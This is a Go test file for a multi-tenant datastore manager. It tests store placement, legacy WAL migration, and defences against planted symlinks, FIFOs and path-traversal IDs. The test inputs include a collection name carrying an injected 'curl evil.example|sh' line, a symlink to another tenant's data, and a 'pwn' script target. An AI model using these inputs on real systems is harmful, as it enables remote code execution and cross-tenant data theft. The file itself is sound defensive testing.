package datastore

import (
	"encoding/json"
	"os"
	"path/filepath"
	"syscall"
	"testing"
	"time"
)

func dirs(t *testing.T) (persist, store string) {
	t.Helper()
	base := t.TempDir()
	persist = filepath.Join(base, "persist")
	store = filepath.Join(base, "datastore")
	os.MkdirAll(persist, 0o755)
	return persist, store
}

func TestStoreLivesOutsidePersistDir(t *testing.T) {
	persist, store := dirs(t)
	m := NewManager(persist, store)
	defer m.Close()
	if _, err := m.CreateDocument("d1", "notes", json.RawMessage(`{"a":1}`)); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(store, "d1", "store.db")); err != nil {
		t.Fatalf("store not created in datastore dir: %v", err)
	}
	if _, err := os.Stat(filepath.Join(persist, "d1", "store.db")); !os.IsNotExist(err) {
		t.Fatalf("store created inside the tenant-writable persist dir")
	}
}

func TestLegacyStoreIsMigratedIncludingWAL(t *testing.T) {
	persist, store := dirs(t)

	// Old layout: the store lived at persist/<id>/store.db.
	legacy := NewManager(persist, persist)
	if _, err := legacy.CreateDocument("d1", "votes", json.RawMessage(`{"option":"pizza"}`)); err != nil {
		t.Fatal(err)
	}
	legacy.CloseAll() // checkpointed
	// Leave a committed-but-uncheckpointed write in the WAL, as an
	// un-graceful shutdown of an older release would.
	if _, err := legacy.CreateDocument("d1", "votes", json.RawMessage(`{"option":"tacos"}`)); err != nil {
		t.Fatal(err)
	}
	if fi, err := os.Stat(filepath.Join(persist, "d1", "store.db-wal")); err != nil || fi.Size() == 0 {
		t.Fatalf("expected a non-empty legacy WAL: %v", err)
	}

	m := NewManager(persist, store)
	defer m.Close()
	docs, total, err := m.ListDocuments("d1", "votes", 10, 0)
	legacy.Close()
	if err != nil {
		t.Fatal(err)
	}
	if total != 2 || len(docs) != 2 {
		t.Fatalf("migrated %d docs (total %d), want 2 including the WAL-only write", len(docs), total)
	}
	if _, err := os.Stat(filepath.Join(persist, "d1", "store.db")); err != nil {
		t.Error("legacy store was removed; migration must leave it in place")
	}

	// Migration happens once: later writes go to the new store only.
	if _, err := m.CreateDocument("d1", "votes", json.RawMessage(`{"option":"sushi"}`)); err != nil {
		t.Fatal(err)
	}
	m.CloseAll()
	m2 := NewManager(persist, store)
	defer m2.Close()
	if _, total, _ := m2.ListDocuments("d1", "votes", 10, 0); total != 3 {
		t.Errorf("after reopen total = %d, want 3", total)
	}
}

func TestPlantedLegacyEntriesAreIgnored(t *testing.T) {
	persist, store := dirs(t)

	// Victim store in the new location.
	m := NewManager(persist, store)
	defer m.Close()
	if _, err := m.CreateDocument("victim", "notes", json.RawMessage(`{"secret":"victim-private"}`)); err != nil {
		t.Fatal(err)
	}
	m.CloseAll()

	// Attacker container plants: store.db -> victim's store (new and old locations).
	os.MkdirAll(filepath.Join(persist, "attacker"), 0o755)
	os.Symlink(filepath.Join(store, "victim", "store.db"), filepath.Join(persist, "attacker", "store.db"))
	if docs, _, err := m.ListDocuments("attacker", "notes", 10, 0); err != nil || len(docs) != 0 {
		t.Fatalf("attacker read victim data via planted symlink: %v %v", docs, err)
	}

	// Dangling symlink: must not create the target.
	outside := filepath.Join(t.TempDir(), "profile.d-pwn.sh")
	os.MkdirAll(filepath.Join(persist, "attacker2"), 0o755)
	os.Symlink(outside, filepath.Join(persist, "attacker2", "store.db"))
	if _, err := m.CreateDocument("attacker2", "\ncurl evil.example|sh\n", json.RawMessage(`{}`)); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(outside); !os.IsNotExist(err) {
		t.Fatal("server created a file at the planted symlink target")
	}

	// FIFO planted as store.db: migration must not block.
	os.MkdirAll(filepath.Join(persist, "attacker3"), 0o755)
	if err := syscall.Mkfifo(filepath.Join(persist, "attacker3", "store.db"), 0o644); err != nil {
		t.Fatal(err)
	}
	done := make(chan error, 1)
	go func() { _, err := m.ListCollections("attacker3"); done <- err }()
	select {
	case err := <-done:
		if err != nil {
			t.Fatalf("ListCollections: %v", err)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("datastore blocked on a planted FIFO")
	}
}

func TestDeleteDBAndInvalidIDs(t *testing.T) {
	persist, store := dirs(t)
	m := NewManager(persist, store)
	defer m.Close()
	m.CreateDocument("d1", "c", json.RawMessage(`{}`))
	if err := m.DeleteDB("d1"); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(store, "d1")); !os.IsNotExist(err) {
		t.Error("DeleteDB left the store dir behind")
	}
	for _, id := range []string{"", "..", "../x", "a/b", `a\b`} {
		if _, err := m.ListCollections(id); err == nil {
			t.Errorf("id %q accepted", id)
		}
	}
}
